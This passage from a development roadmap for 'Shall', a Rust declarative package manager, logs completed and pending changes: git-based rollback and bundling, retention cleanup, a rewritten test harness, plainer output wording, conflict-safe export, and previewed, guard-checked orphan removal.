    a user with existing `config.hooks` must now run `shall lock` once before the next sync — the
    intended II.12 behaviour, but a change. (4) ~~The version-pin `locks.json` still sits beside
    `locks/` — its migration under `locks/` (below) is unchanged.~~ **DONE, 2026-07-17 — moved to
    `locks/versions.json`, joining the hook and extras ledgers; `locks/` is now the one home for
    all lock state (II.6). All read/write/doctor/help sites updated.**
- Commit on successful sync only. snapshot → apply → commit. Tag the snapshot.
- ~~`git checkout` + `sync` = rollback. Delete the generation format.~~ **DONE, 2026-07-17
  (owner-approved migration, steps A–C).** (A) `shall rollback <ref>` checks out the manifests at
  a git commit then syncs — the one rollback; the per-package/`--with-config` flags are gone
  (git checkout is whole-config). (B) The `cockpit` TUI was rebuilt on git history (timeline =
  commit log; each row shows the manifest lines that commit changed, via
  `GitManager::commit_manifest_changes`; rollback checks out + syncs). (C) `src/app/generation.rs`
  (745 lines) and the whole subsystem deleted — `record_generation`, `rollback_to`,
  `generation_store`, `handle_generation`, the `generation` CLI command + args,
  `RetentionConfig.generations`, and `undo`'s `restore_matching_generation` (a whole-`/` snapshot
  already reverts manifests + registry). **Checked:** `cargo check --lib`/`--bin`/`--tests` all
  clean, no warnings; unit tests written (cockpit render + `parse_manifest_changes`), not run.
- ~~`shall diff COMMIT COMMIT` in packages, not text.~~ **DONE, 2026-07-17.** `shall diff <from>
  [to]` prints the manifest lines added/removed between two commits (omit `to` → vs the working
  tree), plus an `N added, M removed` tally. Since manifests are package declarations, the diff of
  the config files IS the package-level story — new `GitManager::diff_manifest_changes` runs `git
  diff` limited to `modules/profiles/active/priority/schedules` and keeps the `+`/`-` lines (shared
  `parse_manifest_changes` with the cockpit). `cargo check --lib`/`--bin` clean; a git-repo unit
  test written (not run).
- ~~`bundle` = `git bundle` + artifacts + registry, **honest per-backend about what can't be
  bundled**.~~ **DONE, 2026-07-17.** It already copied the whole config root + `packages.json` +
  artifacts (with per-backend skip reporting); added the two missing halves: a `git bundle
  create --all` → `config.bundle` (full manifest history, so the air-gapped host can `rollback`
  to any commit — new `GitManager::bundle`, returns false + honestly reported when there's no
  repo/commits), and a copy of the ownership `registry.json` from the data root (II.1 — it lives
  beside the config, not in it). The bundle output now states each part's inclusion plainly
  (included / NOT included and why). `cargo check --lib`/`--bin` clean.
- ~~One retention engine.~~ **DONE, 2026-07-17.** There were two: generations and the `sync`-time
  snapshot prune both used `core::RetentionPolicy` (the correct engine, with the "always keep the
  newest" floor and the Shall-ownership filter), but the `prune` verb's own path (the `auto_prune`
  maintenance path) used a **separate** `SnapshotManager::prune_stale_snapshots` with different
  semantics — notably **no newest-floor**, so if every snapshot was older than `max_age_days` it
  deleted them all, leaving no rollback point. Deleted that duplicate; `prune_snapshots` now goes
  through `prune_with_policy` like `sync` does. Config was also doubled — **owner decision (NO
  LEGACY): the legacy `[snapshots]` `max_age_days`/`max_count` keys are DELETED.**
  `[retention.snapshots]` is the one surface; `Config::snapshot_retention()` reads it, and both
  call sites use it. To avoid a silent behaviour change (an empty policy keeps everything, so
  snapshots would accumulate), `RetentionConfig::default().snapshots` is now active — keep 10 /
  30 days, exactly what the deleted keys used to provide — while generations/manifests keep their
  keep-everything default. The `init -i` wizard writes `retention.snapshots.keep_last`. **Checked:**
  `cargo check --lib`/`--bin` clean, no warnings; **2 unit tests updated but NOT run** (default is
  10/30; explicit policy read straight through) + the wizard tests. The OS-level delete is
  untestable here; the policy resolution + selection is pure.

**Exit:** an air-gapped container restores from a bundle, or bundle says why it can't.

## Phase 5 — Harness and docs

- **Rebuild the harness for the new model — STARTED, 2026-07-17.** The old
  `docker/integration/run-in-container.sh` (1112 lines, built on the deleted `-g` flag +
  `generation`/`lease`, 102 soft assertions) was **DELETED, not kept** (NO LEGACY — a "legacy"
  file is a file to delete on sight; standing rule from the owner). Replaced with a **lean v7
  harness** (~172 lines) driven entirely through the real v7 CLI: `SHALL_CONFIG_DIR`/
  `SHALL_DATA_DIR` isolation, `shall init` to scaffold the II.1 repo, and **HARD** exit-code
  assertions (`ok`/`nok`/`grep_ok`; the run exits non-zero on any hard failure — so G2's
  soft-assertion problem is gone by construction). It covers the Part IV proofs: adopt takes the
  manual set and python3 survives; a protected package is never removed; `purge-undeclared` is not
  a silent mass-delete; plus install→list→idempotency→remove, dry-run safety, git rollback/diff,
  read-only verbs, and a command-surface smoke. **Not run here** (needs Docker — untestable on
  Windows). **Remaining:** re-port the old script's comprehensive *multi-backend real-lifecycle
  sweep + plan-smoke* (cargo/npm/pip/… each installed for real) into this harness — that breadth
  was the old script's value and is a later, container-testable job.
- **G2 — CORRECTED 2026-07-17 (my earlier "moot" was wrong).** The soft assertions are not in
  Rust (the `src/`/`tests/` grep is genuinely empty) — they are in the **shell container harness**
  `docker/integration/run-in-container.sh`, which has **102 `soft "…"` calls** (matches the "104").
  That harness is not merely soft-assertion-heavy, it is **architecturally obsolete**: it is built
  on the deleted `-g` flag (`lx -g "$GDIR"` on nearly every line), plus the deleted `generation`
  command, `lease`, and the old `locks.json` path. It cannot run against v7 at all. So G2 folds
  into "rebuild the harness for the new model" (below) — the container harness needs a rewrite, at
  which point soft→hard is part of the rewrite. **Not started** — it is a large shell rewrite,
  untestable without Docker.
- **G3 — mostly DONE, 2026-07-17.** `shim` (shim_manager tests, S1/S4), `adopt`/`migrate`
  (migrate.rs test module), `cockpit` (rebuilt on git with render tests), and `undo`
  (calculate_diff unit tests just added) are now covered. **`teleport` remains the thin
  gap** — but its core mechanism is the remove→install DAG executed by `Transaction`, which IS
  tested (`dag_test`); only teleport's own "already on target = no-op" / "not found = error"
  branches are unverified, and those need mock-query wiring. Low residual risk.
- ~~**H2:** two error-swallows on safety paths — `sync/mod.rs:463` (failed rollback-remove
  goes unreported), `shell/mod.rs:126` (dropped state write).~~ **DONE — the rollback swallow
  was actually in `core/transaction.rs::rollback` (the line number had drifted): every
  compensating action used `let _ =`, so a rollback that couldn't reinstall a just-removed
  package left it silently MISSING. It now reports each failure by name, returns Err, and all
  three auto-rollback call sites log it. GhostShell's dropped state write (`shell/mod.rs`) now
  warns with the true consequence.**
- **F4:** `--help` asks the registry for the backend count. The README line is generated.

  **The GOAL is met; the MECHANISM named here was not built. 2026-07-19.** Recorded this way on
  purpose, following the SEC5 precedent above — a ruling reported as implemented when only its
  effect holds is the failure mode this document exists to stop.

  The problem F4 names is two numbers for one fact: `args.rs` said "50+ backends", `lib.rs` said
  "33+", the README said "50+", and all three were typed. **All three are now deleted** — the
  `--help` tagline and crate docs describe what the tool does and carry no count, and the
  rewritten README carries none either. Nothing is left to go stale, which is what F4 was for.

  **What does not exist is `--help` querying the registry.** Building the registry needs a
  `CommandExecutor`, the `Config`, and `LuaHooks`, and it loads user-defined backends from
  `custom_backends.toml` — so wiring it into `--help` would make the help text read config and
  a user file from disk, and give `--help` a way to fail. That is a bad trade for a cosmetic
  number.

  **The generated count already exists where the registry is already built:** `shall doctor`
  opens with `Backends: 26 OK, 0 degraded, 17 critical (of 43 total)` — counted from the live
  registry, so it is per-machine and cannot rot. The README points readers there instead of
  quoting a number. **If the owner wants the count in `--help` specifically, that is the
  remaining work and it is not done.**
- ~~**F1:** `network_timeout_secs` — **honour it** (today every consumer applies an
  undocumented `.max(10)` floor, so setting 5 silently gives you 10).~~ **DONE — both consumers
  (`insight.rs` audit client, `main.rs` module-fetch client) now use `.max(1)`, matching
  `node_registry`'s existing guard: honour any value ≥1, reject only a literal 0 (which reqwest
  reads as instant-fail, not "no timeout").**
- ~~**F1:** `max_parallel` — detect the core count.~~ **DONE. `default_max_parallel()` uses
  `std::thread::available_parallelism()` (respects container CPU limits), falls back to 4; the
  Default impl routes through it and the generated template comments the key out** (`config.rs:216`,
  `:304`; `main.rs:3117`). The 2026-07-17 audit flagged this DONE as contradicting II.17 (which
  listed `max_parallel` for deletion) and II.1 ("detected, never configured"). **Owner ruled
  2026-07-17: keep the manual override** — the core count is the default, but you may cap concurrency
  by hand. II.1, II.17, and V.41 were amended to match, so the contradiction is closed, not carried.
  The key is honoured for real: `sync/mod.rs:297` reads it (the old overwrite V.41 called "a lie" is
  gone). F1 is genuinely done.
- ~~**F1:** the generated `priority` file carries its reason in a comment (V.14).~~ **DONE —
  `model::priority::starter_file` (wired into `init` at `main.rs:4457`) already writes the
  "system managers first / pip last / when-block" rationale as the file header.**
- **F5:** fix the false doc comments.

  **DONE 2026-07-19 — but only two of the six were fixed by this session, and the entry deserves
  the split.** F5's list lives in `AUDIT-v6.org:602`. Checked one at a time against `HEAD`:

  - `migrate.rs` — `audit()` documented as a *"destructive Discovery cycle"* in a sentence that
    then said it generates no files and acquires no state. **Already fixed**; `grep -n
    destructive src/app/migrate.rs` is empty.
  - `config.rs` "names removal must never touch" and `parsers/mod.rs` "whatever a manifest says"
    — the audit called both untrue because `remove`, bloatware, leases and transient cleanup all
    bypassed protection. **Both are now true, because the code moved to meet them, not the
    comment**: `essential_names` feeds `guard::inspect` (`guard.rs:236`), which every removal
    path reaches through `enforce`, plus the lease sweep, adoption, and `shall protected`.
  - `planner.rs` — "silent about the consequence, that it makes `plan`/`apply` destructive while
    `sync` isn't". **The consequence no longer exists**: v7's `sync` converges by default, so
    there is no asymmetry left to disclose.
  - **Fixed here:** `context.rs::sweep_expired_leases` documented itself with `shall install
    foo@lease=30d` and "the next explicit `sync`/`prune`" — **`@lease` is not an option key (the
    grammar rejects it with a hint) and `prune` is a deleted command**, so a doc comment was
    teaching a reader two things that error out. It now says `@expires`. Three surviving "ghost
    shell" references went too (R14).

  **Also audited mechanically, and clean:** every ``name()`` in a comment resolves to a defined
  symbol, and every file path named in a comment either exists or is explicitly marked as the
  old layout (`locks.json`, `policy.toml` — both phrased as what was replaced).
- ~~**P6** goes in `CLAUDE.md`.~~ **DONE — repo-root `CLAUDE.md` carries P6 (comment states a
  constraint, nothing else) plus NO LEGACY, one `backend:name` parser, every-removal-path-guards,
  prefer-deleting, and the verify chain.**

### Rough edges — the 2026-07-17 review pass (owner-approved, one line each)

A read-through of the actual code for things that are silly, confusing, or unintuitive — silly
messages *and* silly features (a feature no user wants, two features that are really one, or a
feature with a better way to do it). Each line below is an owner-approved change, not a proposal.
**These are NO-LEGACY deletions: better code already exists (edit the file, sync). Do not
preserve the old thing or build a compatibility helper — remove it. The teardown shape is the
implementing agent's call; that it goes is not.**

- **R1 — Kill the theatrical house voice.** The tool narrates routine work like a spaceship:
  `Shall Kernel: … kernel initialized successfully` on **every** command (`context.rs:116`),
  `Kernel: Commencing system-wide batch upgrade` (`context.rs:457`, `:446`, `:744`), `GhostShell:
  Dropping into hardened sandbox` / `Purging ephemeral state` (`shell/mod.rs:101`,`:114`,`:138`),
  `Cleaner: Initiating deep system cleanup` (`clean.rs:15`), `Teleporter: Executing atomic
  transition transaction` (`teleport.rs:124`). Logging defaults to `info` on stderr
  (`main.rs:43-46`), so all of it reaches ordinary users. Two fixes: (a) drop the
  `Component: TheatricalVerb…` style for plain, quiet language, and (b) demote pure-status lines
  like "kernel initialized" to `debug!` so they stop printing every run. The bar is `apt`/`dnf`:
  near-silent on a normal run.

  **DONE 2026-07-19.** 149 log lines lost a `Component:` prefix, and the theatrical verbs went with
  them ("Commencing system-wide batch upgrade" → "upgrading all packages"). Pure-status lines were
  demoted to `debug!`: the kernel banner, the bootstrap line, service assembly, "Dropping into
  hardened sandbox", both cleanup lines, and `Heal`'s "already verified via WAL". **One judgement
  call the entry did not make, recorded because it is a line someone could reasonably draw
  elsewhere: Shall's self-branding prefixes were stripped (`Kernel:`, `GhostShell:`, `Cleaner:`,
  `Migrator:`, `Resolver:`, `Transaction:`, `Journal:`, …) but backend-name prefixes were kept**
  (`Cargo:`, `DNF:`, `Pacman:`). The first is the tool narrating itself; the second says *which
  package manager acted*, which is the one thing `apt`/`dnf` output does tell you.
  `grep -rn "Kernel:\|GhostShell\|Cleaner:" src/` is silent.

- **R2 — Delete `teleport` outright.** A teleport is a prefix rewrite: `apt:nginx` → `snap:nginx`,
  then sync. The declarative model already does that — change the backend on the line and sync
  removes it from the old backend and installs it on the new. But `Teleporter` (`app/teleport.rs`)
  builds its **own** remove→install `StableDiGraph` and runs `Transaction::execute()` directly
  (`teleport.rs:107-133`), and `core/transaction.rs` has **no** guard call — so
  `teleport python3 snap` rips out `apt:python3` with no protected/essential/max-removal check.
  It is a second transaction engine *and* a guard bypass, for an operation that is one line-edit.
  Delete the command, `Teleporter`, `move_the_line`, and the CLI entry (`cli/args.rs:343-349`,
  handler `main.rs:3101`). A backend move is "rewrite the prefix, sync" — nothing more. If a
  convenience verb is ever wanted it must route through `handle_sync` (guard included), never its
  own transaction.

  **DONE 2026-07-19.** `src/app/teleport.rs` deleted; `App::teleporter`, `AppServices::teleporter`,
  the `mod`/`pub use`, the CLI variant and `handle_teleport` all removed. Two things went with it
  that the entry did not name: `GhostMetadata::teleported_to` (a field only ever written `None` —
  dead the moment the writer left) and the `Some("teleport")` provenance arm in `insight.rs`, which
  described a source nothing can produce any more. The two tests that named the feature
  (`test_e2e_cross_backend_teleport`, `test_teleport_api_consistency_on_missing_package`) were
  deleted with it, not ported. `grep -rni teleport src/ tests/` is silent.

  **Re-verified 2026-07-24: teleport is BACK, and R2's own ruling is why it is allowed.** The
  imperative `Teleporter` (its own transaction, guard-bypassing) is still gone; what exists now
  is a *declarative* `teleport` — `handle_teleport` → `App::retarget` (rewrite the line) →
  `handle_sync` (the guard). R2 said a convenience verb is fine "if it routes through
  `handle_sync`, guard included, never its own transaction", which is exactly this. The stale
  half is this entry's "grep is silent"; the safe half (one transaction engine) holds.

- **R3 — Delete the imperative `shim` command; shims are declarative only.** A shim is a small
  PATH stand-in that forwards to a managed tool. It is already produced declaratively: `@shim=true`
  on a package line, and `sync`'s `reconcile_all_shims` (`sync/mod.rs:148`,`:360`) creates it — and
  owns it (an imperatively-made shim is cleaned up on the next sync if the line lacks `@shim`). The
  `shim` command (`cli/args.rs:106-113`, handler `context.rs:828`) is a second, self-undoing path,
  and its **required** `--source` flag is discarded (`create_shim` binds it to `_source_spec` and
  never reads it) — a mandatory flag that does nothing. Owner ruling: go fully declarative. Delete
  the command and the dead flag; `@shim=true` + sync is the only way to make a shim.

  **DONE 2026-07-19.** The `Shim` CLI variant, `handle_shim`, and the `App::create_shim(binary,
  _source_spec)` wrapper that swallowed the dead flag are gone. `ShimManager::create_shim` stays —
  it is what `sync`'s `reconcile_all_shims` calls, and it never took a source in the first place.

  **And the flag was not dead, it was homeless — closed 2026-08-09 (`Y18`.3).** Deleting the
  command deleted the *caller* of `--source`; `source` stayed a legal option on the `shim:` line
  that replaced it, and still nothing read it. The line names a provider now and the shim runs it:
  `Runner::shim_spec` reads `@source=` off the declaration at exec time. Fixing that meant reading
  the shim's execution path end to end for the first time — `exec_shim` had no test caller
  anywhere — which turned up the reason the mechanism had never been exercised: it resolved the
  shimmed name through `PATH`, found the shim, and re-entered Shall. Both halves are covered now.

- **R4 — Delete `generation rollback`; it is a subset of top-level `rollback`.** Both dispatch to
  the same `rollback_to()` (`main.rs:135` and `:1986`); `generation rollback` just hardcodes
  `with_config = false` (`:1986`). Top-level `rollback` takes `--package` and `--with-config`, so it
  does everything the generation form does and more. Owner ruling: delete `GenerationCommand::Rollback`,
  keep the top-level `rollback`.

  **ALREADY TRUE 2026-07-19 — nothing to delete, and the entry was describing a tree that no longer
  exists.** There is no `GenerationCommand`, no `Commands::Generation`, and no `rollback_to`
  anywhere in `src/`: Phase 4 moved history onto git, and the whole generation command family went
  with it. Top-level `rollback` now takes a git `reference`, not the `--package`/`--with-config`
  pair this entry credits it with. **This is the stale-in-the-other-direction failure the Part VII
  warning describes** — the fix was to check, and the check was three greps.

- **R5 — Fix `unmanage`'s broken confirmation output (key mismatch).** The result JSON is built
  with key `"lines_removed"` (`main.rs:2950`) but the human printer reads `"manifest_lines_removed"`
  (`:2971`, `:2989`) — a key that never exists. So the count always prints 0 and the "removed
  declaration … from …" lines never show. The command does the work; only its output lies. Make the
  keys agree.

  **DONE 2026-07-19.** The writer's key won; both readers now say `lines_removed`.

- **R6 — Plain notification emails; no emoji, no "Mission-Critical", no version.** The email
  subject bakes in emoji (`🚨 Shall CRITICAL - …`, `notify.rs:151`), the body is titled "Shall
  Mission-Critical Report" (`:153`), and the error level is "Shall CRITICAL" (`:35`) — theatrical
  for a package-upgrade summary. The footer also hardcodes a stale version, "Automated Management
  via Shall v5.0.0" (`:161`; tool is v6). Owner ruling: plain subject with no emoji, drop
  "Mission-Critical", and the footer reads exactly "Automated Management via Shall" — no version
  string at all (nothing to go stale).

  **DONE 2026-07-19.** `NotificationLevel::emoji()` deleted outright rather than emptied — with the
  subject rebuilt as `"{title_prefix} - {subject}"` nothing called it. `Shall CRITICAL` → `Shall
  Error`, the body header → "Shall Report", the footer → "Automated Management via Shall". The entry
  named one `emoji()` call site; there were **three** (the subject line plus two `info!` fallbacks
  used when desktop notification is unavailable), and those now print the level name.

- **R7 — Strip all marketing language; "mission-critical" appears nowhere.** Replace the `--help`
  tagline and crate docs with a genuinely descriptive line (what it *does*: a declarative package
  manager — edit a file, sync the machine to match). This is a sweep, not one string. Kill every
  "mission-critical", "high-performance", "DAG-based orchestration", "enterprise/blazing/world-class"
  wherever it appears: `cli/args.rs:4-5`,`:12`,`:106`; `lib.rs:1`,`:3`; `notify.rs:153` (covered by
  R6); `context.rs:76`; `services.rs:98`; `core/state.rs:118`; `bin/shim.rs:4`; `main.rs:50` comment.
  Two of those log lines also carry stale hardcoded versions ("v3.6.0" at `services.rs:98`) — delete
  the version, don't update it. The test: help and output should describe the tool plainly, the way
  `apt`/`dnf` do, with zero adjectives selling it.

  **DONE 2026-07-19.** `--help` tagline, `lib.rs` crate docs, `bin/shim.rs`, `core/state.rs`,
  `main.rs`'s shim comment and `sync`'s "(DAG-based)" help all rewritten to say what the thing does.
  The stale versions were deleted, not updated (`v3.6.0` in the services banner went with the banner
  itself in R1's demotion; `v5.0.0` in the mail footer went in R6). **Two counts also went, and the
  entry did not ask for it: "50+ backends" and "33+ backends" were stale in opposite directions and
  disagreed with each other in the same repo.** The replacement text carries no number, so there is
  nothing left to rot — which is F4's goal reached by deletion rather than by wiring `--help` to the
  registry. **F4 is therefore narrower than it was, not done: the README line it also names is
  untouched.**

- **R8 — Rename `--i-really-mean-it` to `--allow-mass-purge`.** `purge-undeclared` guards itself with
  the jokey `--i-really-mean-it` (`cli/args.rs:141`, used at `main.rs:2809`,`:2819`), while every
  sibling destructive gate is sober and consistent: `--allow-mass-removal`, `--allow-mass-install`
  (`args.rs:36`,`:43`). Rename it into that family — `--allow-mass-purge` — and update the flag, its
  handler param, and the hint text at `main.rs:2819`. One vocabulary for the guard, no jokes.

  **DONE 2026-07-19.** Flag, the `allow_mass_purge` field, the handler parameter and the hint text.
  `grep -rn "i-really-mean-it" src/` is silent.

- **R9 — General rule: no emoji and no self-branding in user-facing output.** Output states the
  plain fact and the action to take; it does not decorate with emoji or narrate itself as "Shall
  Insight" / "Semantic analysis". Concrete sites: the dependency hints at `diagnostics.rs:134`,`:235`
  (`💡 Shall Insight: Semantic analysis identified a missing dependency` → `missing dependency: X —
  try: shall install X`), and the notification emoji at `notify.rs:23-26`,`:151` (covered by R6).
  A sweep confirmed those are the only two files with emoji, but this is a **standing rule** for all
  new output too: plain text, name the problem, name the fix.

  **DONE 2026-07-19.** Both `diagnostics.rs` hints are plain; the notification emoji went in R6.
  **Three non-emoji symbols were deliberately kept and are recorded here so the next sweep does not
  read them as a miss:** `✓`/`✗` in the metrics summary, `★` marking active profiles in `profile
  list` help, and a `✓` inside a snap-output test fixture. They carry information rather than
  decorating, which is the distinction the rule is drawing.

- **R10 — Standardize the dry-run label to `[DRY-RUN]`.** It is uppercase almost everywhere, but two
  spots print lowercase `[dry-run]` — `bisect.rs:84` and `go.rs:159`. Same concept, one spelling: make
  both `[DRY-RUN]`.

  **DONE 2026-07-19 — and there was a third site the entry missed**, `main.rs`'s canary dry-run line.
  All three now read `[DRY-RUN]`.

- **R11 — Collapse `watch`'s duplicated sync pipeline into one shared reconcile.** `watch_reconcile`
  (`main.rs:515+`) hand-copies `handle_sync`'s body — resolve model, `enforce_policy`,
  `apply_repositories`, `ChangePlanner`, `print_flight_plan`, `sync_engine().sync()` — and its own
  comment admits "the same three ordering phases sync does." The `watch` feature is legitimate and it
  does go through the guard (`GuardScope::Watch`), so this is not a safety hole — it is a
  two-of-everything smell: change sync's ordering and `watch` silently drifts unless someone updates
  both. Not a deletion — a consolidation: extract one shared reconcile that both `handle_sync` and
  `watch_reconcile` call, with `watch` passing an unattended/no-confirm scope. Delete the copy.

  **DONE 2026-07-19.** One `reconcile(app, Reconcile { locked, json, scope, confirm })`;
  `handle_sync` passes `confirm: true` / `GuardScope::Sync`, `watch_reconcile` passes
  `confirm: false` / `GuardScope::Watch`, and the copy is gone. **The copy had already drifted,
  which is the entry's own prediction coming true:** `watch`'s "nothing to do" test checked
  packages and dependents but not schedules, so a config whose only change was a `schedule:` line
  read as a no-op on a watch tick and as real work under `sync`. Both now use sync's three-way
  test.

- **R12 — Rename `cockpit` to a descriptive name.** The command (alias `tui`, `args.rs:360-363`)
  opens an interactive browser for generations, but is named "Time-travel cockpit" — nobody scanning
  `--help` guesses `cockpit` = "browse my generations." Rename to something plain like `browse` or
  `history`, keep `tui` as an alias, and drop the "time-travel" wording (also covered by R7). Exact
  name is the implementing agent's call.

  **DONE 2026-07-19 — the name is `history`, `tui` kept as the alias.** `browse` was the other
  candidate and lost because the thing being browsed is the manifest history specifically, and
  `history` says so without a second word. `ui/cockpit.rs` → `ui/history.rs`, `Cockpit` →
  `HistoryBrowser`, `CockpitAction` → `HistoryAction`. **The help text also stopped saying
  "generations", which no longer exist** — it browses commits (II.1: git IS the history).

- **R13 — Fix `uninstall`'s help wording.** Command help says "Imperatively uninstall one or more
  packages" and the arg help says "Names of packages to purge" (`args.rs:307-309`). "purge" collides
  with the separate `purge-undeclared` command, and "Imperatively" is jargon that also contradicts the
  model — uninstall is undeclare + sync, i.e. declarative. Plain: "Uninstall one or more packages" /
  "Names of packages to uninstall."

  **DONE 2026-07-19.**

- **R14 — Drop the "ghost shell" metaphor; don't clobber the user's prompt.** The `shell` command
  (ephemeral shell with packages loaded) brands itself "ghost shell" (`args.rs:353`), sets
  `SHALL_GHOST=true`, and forces `PROMPT_COMMAND` to prefix `(shall-ghost)` (`shell/mod.rs:175`,`:218`),
  which can stomp a user's own prompt setup. Rename to plain "ephemeral shell", and use a
  non-intrusive session marker (an env var the user can opt into displaying) instead of overwriting
  `PROMPT_COMMAND`.

  **DONE 2026-07-19.** The `PROMPT_COMMAND` override is deleted — nothing replaces it, because the
  marker the entry asks for already existed: the session env var, renamed `SHALL_GHOST` →
  `SHALL_EPHEMERAL_SHELL`, which a user can show in their own prompt if they want it. The type
  `GhostShell` → `EphemeralShell` and the "ghost" wording is gone from help and comments.

- **R15 — "Flight plan" → plain "Planned changes".** The change preview header prints "Flight plan:"
  (`main.rs:3515`), and the aviation metaphor recurs in `--quiet` help and config comments
  (`args.rs:58`, `config.rs:208`, `main.rs:445`). Rename to something plain like "Planned changes:"
  everywhere the phrase appears.

  **DONE 2026-07-19.** The header, the `--quiet` help, the config comment and the `main.rs` comment.
  `print_flight_plan` is still the function's name — internal, not user-facing, and renaming it
  touches three call sites for no reader's benefit. **Flagged rather than silently left:** if the
  next reader disagrees, it is a one-line rename.

- **R16 — Tone down the shouty `THERE IS NO UNDO FOR THIS.`** Printed in all-caps at `main.rs:2859`
  and `:2867` — the loudest string in the tool. The warning is justified for a destructive command,
  but sentence case carries it: "This cannot be undone." Fix both spots.

  **DONE 2026-07-19.** Both spots.

- **R17 — `export` must never silently overwrite; handle the conflict.** `export()` does
  `tokio::fs::write(path, text)` with no existence check, no backup, no `--force` (`export.rs:179`);
  the default out dir is `.` and with no `--format` it writes **every** format (`export.rs:158`). So
  `shall export` in a Node project overwrites the real `package.json` with a Shall stub — and
  `handle_export` has no dry-run branch (`main.rs:3579`), so `--dry-run` clobbers it too. Meanwhile
  `module create` / `config init` / `init` all refuse to overwrite without `--force`. Fix:
  (a) honor `--dry-run` (write nothing, report what *would* be written); (b) **never silently clobber
  an existing file** — on a name collision, write to a non-colliding name (append a suffix, e.g.
  `package.shall.json`) or merge into the existing file where the format makes merge well-defined
  (e.g. appending `Brewfile` lines), never a blind replace; (c) `--force` for a deliberate plain
  overwrite. The default must be conflict-safe, not destructive.

  **DONE 2026-07-19 - the non-colliding-name option, not merge.** `export` returns an `Outcome`
  per format (`NoPackages` / `Wrote` / `WroteBeside` / `WouldWrite`) instead of a bare `wrote?`
  flag, so the caller can say where the bytes actually went. A taken name goes to
  `package.shall.json`, and if *that* is taken too, `package.shall.json.2` - a second export must
  not clobber the first export's fallback either. `--force` overwrites deliberately; `--dry-run`
  writes nothing and names the path it would have used.

  **Merge was rejected**: it is well-defined for `Brewfile` and `requirements.txt` and not for
  `package.json`, where merging Shall's stub into a real project's dependency tree is a
  destructive edit wearing a safe word. One rule across four formats beats two rules and a
  footnote.

  **Verified against the real binary, not only unit tests** - in a scratch directory holding a
  genuine `package.json`: dry-run wrote nothing, the plain run left the real file byte-identical
  and wrote `package.shall.json`, a second run wrote `package.shall.json.2`, and `--force`
  replaced the original. Unit tests cover `beside()` and `free_path()`.

- **R18 — `rollback` must refuse to apply unconfirmed in a non-interactive shell, like `sync` does.**
  In `rollback_to` (`main.rs:1897-1911`) the confirmation TUI runs only `if stdin().is_terminal()`, so
  a non-interactive shell (pipe/CI/cron) without `--yes` skips the check and falls through to apply.
  `handle_sync` in the same case hard-bails ("Refusing to apply changes without confirmation in a
  non-interactive shell", `main.rs:450-457`). So `echo | shall rollback <gen>` applies unprompted. It
  still routes through `GuardScope::Rollback` (protected packages safe), but the missing confirmation
  is a real sibling inconsistency. Fix: mirror `sync` — bail without `--yes` in a non-interactive shell.

  **DONE 2026-07-19, and the entry described code that no longer exists.** There is no
  `rollback_to`: Phase 4 rebuilt `rollback` on git, and it now delegates to `handle_sync`, which
  already carries the non-interactive bail. **So the reported bug was fixed - but a worse one had
  taken its place underneath it.** `handle_rollback` runs `git.checkout_files(reference)` *before*
  calling `handle_sync`, so a non-interactive `shall rollback <ref>` without `--yes` overwrote the
  manifests and only then refused to converge the machine - leaving the files rolled back and the
  system not, which is the half-applied state rollback exists to avoid. The bail now runs before
  the checkout.

- **R19 — `clean` must preview, respect the guard, and stop being blind.** Today `clean_orphans`
  (`context.rs:851-856`) loops **every** available backend and runs native orphan removal with
  auto-confirm baked in (`apt autoremove -y`, `pacman -Rs --noconfirm`, `dnf autoremove -y`, …) — no
  preview, and outside Shall's `protected_packages`/`max_removals` guard (these are native-orphan
  removals the manager decides). Owner ruling:
  - **Orphan removal stays** (that is what it should do), but it must **show what it will remove and
    confirm** — the same flight-plan-then-confirm shape as `sync` — and **respect the protected list**,
    not run `-y`/`--noconfirm` blind.
  - The name "clean" reads as janitorial (caches). **Rename** it to say what it does (e.g.
    `remove-orphans`) if that is clearer.
  - **Cache-cleaning is a separate real need that must also exist** — either a second command
    (e.g. a cache cleaner) or one command with two modes. Both jobs (orphans, caches) must be doable.
    The exact command topology is the implementing agent's call; that both exist and that orphan
    removal previews + respects the guard is the ruling.

  **DONE 2026-07-19 - two commands: `remove-orphans` and `clean-cache`.** `clean` is deleted.
  `remove-orphans` lists every backend's orphan set, prints it under "Planned changes:", puts the
  whole set through `guard::enforce` (so the protected list and the removal ceiling judge the
  total, not one backend at a time), asks, and then removes **exactly the names it showed** via
  each backend's ordinary `remove` - not the native `autoremove`, whose set can move between the
  preview and the answer. `clean-cache` needs no preview and no guard because it removes no
  installed package.

  **The trait split is what made the preview possible.** `Upgradable::clean_orphans` did the
  listing and the removing in one call, which is why there was nothing to show: it was replaced by
  `list_orphans()` (names, no side effects) and `clean_cache()`. Twelve backends' `clean_orphans`
  stubs were deleted outright - they returned `Unsupported`, which is now the trait default.

  **Three operations were misfiled as orphan removal and are cache cleaning**: `mise prune`,
  `pnpm store prune`, and `nix-collect-garbage`. So was `xbps-remove -Oy` - `-O` cleans the cache;
  orphan *removal* on xbps is `-o`. **The old `clean` had been cleaning caches on four backends
  while reporting orphan removal, and removing real packages on the others, under one name.**

  **The judgement call, recorded because it could reasonably go the other way:** `emacs`, `flatpak`
  and generic-with-`orphan_args` (apt) remove orphans natively but cannot enumerate them. Deleting
  that capability would have been a feature removal nobody approved (rule 4); folding it into a
  list the user was shown would be a lie, since those packages are not in it. So they run *after*
  a confirmation that names them and says plainly that their removals could not be previewed or
  checked against the protected list. **If the owner would rather those backends simply lose orphan
  removal until they can list, that is a one-line change** - the predicate is
  `Upgradable::has_native_orphan_removal`.

  **RULED 2026-07-22: the owner took that change, and more of it.** The judgement call above was
  sound about the trade and wrong about the safety, because the sentence naming the unpreviewable
  backends is printed *by the confirmation*, and `--yes` skips the confirmation. See **V.56**;
  the rule is in **II.10** and **II.11c**. A backend that cannot list is now asked by dry run
  (`apt-get autoremove --dry-run`, `dnf autoremove --assumeno`) and joins the enumerated set; one
  that cannot even do that loses orphan removal and is named. The native-verb branch is deleted,
  not gated.

  **`has_native_orphan_removal` exists because of a bug in this session's own first draft:** the
  code asked whether a backend supported unlistable removal by *calling* `clean_orphans` and
  checking for `Unsupported` - which performed the removal it was seeking permission for. A
  side-effect-free predicate replaced the probe.

  **Also deleted: `src/app/clean.rs`.** A second, 60-line orphan-cleaning implementation that was
  not listed in `app/mod.rs` and therefore never compiled or ran. Two of everything, where the
  second one was already dead.

- **R20 — Auto-remediation swallows its state-save failure.** When failure diagnostics auto-installs
  a suggested package and persists the registry, `diagnostics.rs:206` writes
